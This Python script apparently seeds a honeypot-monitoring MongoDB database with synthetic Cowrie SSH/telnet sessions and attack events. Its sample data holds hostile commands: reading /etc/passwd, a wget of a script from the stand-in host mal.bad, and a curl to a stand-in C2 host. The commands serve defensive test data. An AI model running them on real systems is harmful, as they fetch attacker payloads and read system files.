from __future__ import annotations

import random
import uuid
from datetime import datetime, timedelta

from pymongo import MongoClient

from app.config import settings


def main() -> None:
    random.seed(42)
    client = MongoClient(settings.mongo_uri)
    db = client[settings.mongo_db_name]

    now = datetime.utcnow()
    ips = [f"203.0.113.{i}" for i in range(10, 30)]
    services = ["ssh", "telnet", "http"]
    usernames = ["root", "admin", "ubuntu", "user", "test"]
    passwords = ["123456", "password", "admin", "qwerty", "toor"]
    commands = ["uname -a", "id", "cat /etc/passwd", "wget http://mal.bad/a.sh", "curl http://c2.bad/ping"]

    sessions = []
    attacks = []

    for i, ip in enumerate(ips):
        session_id = uuid.uuid4().hex[:16]
        start = now - timedelta(minutes=60 - i * 2)
        duration = random.randint(80, 240)
        event_count = random.randint(3, 8)
        service = random.choice(services)

        session_commands = random.sample(commands, k=min(3, len(commands)))
        creds = [{"username": random.choice(usernames), "password": random.choice(passwords)} for _ in range(2)]

        sessions.append(
            {
                "session_id": session_id,
                "source_ip": ip,
                "source_port": random.randint(30000, 60000),
                "destination_port": 22 if service in {"ssh", "telnet"} else 80,
                "protocol": service,
                "start_time": start,
                "end_time": start + timedelta(seconds=duration),
                "duration_seconds": float(duration),
                "commands": session_commands,
                "credentials_attempted": creds,
                "event_count": event_count,
                "country": random.choice(["US", "DE", "IN", "BR", "CN"]),
                "city": random.choice(["New York", "Berlin", "Mumbai", "Sao Paulo", "Shenzhen"]),
                "created_at": start,
            }
        )

        for n in range(event_count):
            ts = start + timedelta(seconds=n * random.randint(6, 20))
            event_type = "command_input" if n >= 2 else "login_attempt"
            attacks.append(
                {
                    "event_id": uuid.uuid4().hex,
                    "timestamp": ts,
                    "source_ip": ip,
                    "source_port": random.randint(30000, 60000),
                    "country": sessions[-1]["country"],
                    "city": sessions[-1]["city"],
                    "service": service,
                    "honeypot": "cowrie",
                    "event_type": event_type,
                    "username": random.choice(usernames),
                    "password": random.choice(passwords) if event_type == "login_attempt" else None,
                    "command": random.choice(commands) if event_type == "command_input" else None,
                    "session_id": session_id,
                    "protocol_metadata": {"dst_port": sessions[-1]["destination_port"]},
                    "raw_event": {"src_ip": ip, "eventid": f"cowrie.{event_type}"},
                    "created_at": ts,
                }
            )

    if sessions:
        db.sessions.insert_many(sessions)
    if attacks:
        db.attacks.insert_many(attacks)

    print({"inserted_sessions": len(sessions), "inserted_attacks": len(attacks), "db": settings.mongo_db_name})
    client.close()


if __name__ == "__main__":
    main()
